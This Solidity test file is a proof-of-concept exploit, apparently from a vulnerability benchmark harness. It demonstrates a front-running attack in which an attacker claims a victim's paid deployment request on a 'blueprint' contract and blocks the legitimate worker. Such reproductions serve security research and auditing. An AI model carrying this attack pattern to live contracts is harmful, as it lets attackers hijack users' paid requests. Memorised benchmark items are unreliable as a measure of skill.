// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L05_r1 is ExhibitHarness {
    address internal victim;
    address internal attacker;
    address internal worker;
    bytes32 internal projectA;
    bytes32 internal projectB;
    bytes32 internal requestA;
    bytes32 internal requestB;

    string internal constant PROPOSAL = "proposal";
    string internal constant SERVER_URL = "app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);

        victim = vm.addr(0xA11CE);
        attacker = address(0xB0B);
        worker = address(0xCAFE);

        _attacker(attacker);

        _setupPayment();
        _createRequests();

        // Baseline: legitimate worker claims request A successfully.
        bytes memory dataBefore =
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectA, requestA);
        vm.prank(worker);
        bool okBefore = _probe("workerClaim", address(blueprint), dataBefore);
        assertTrue(okBefore, "legitimate claim before attack should succeed");

        // Attack: malicious worker front-runs and claims request B.
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projectB, requestB);

        // After attack: legitimate worker cannot claim fresh request B.
        bytes memory dataAfter =
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectB, requestB);
        vm.prank(worker);
        bool okAfter = _probe("workerClaim", address(blueprint), dataAfter);
        assertFalse(okAfter, "legitimate claim after attack should revert");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 300e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createRequests() private {
        projectA = keccak256("projectA");
        projectB = keccak256("projectB");

        (bytes memory sigA,) = generateSignature(projectA, PROPOSAL, SERVER_URL);
        vm.prank(victim);
        requestA = blueprint.createAgentWithTokenWithSig(
            projectA, PROPOSAL, address(0), SERVER_URL, address(mockToken), sigA
        );

        (bytes memory sigB,) = generateSignature(projectB, PROPOSAL, SERVER_URL);
        vm.prank(victim);
        requestB = blueprint.createAgentWithTokenWithSig(
            projectB, PROPOSAL, address(0), SERVER_URL, address(mockToken), sigB
        );
    }
}
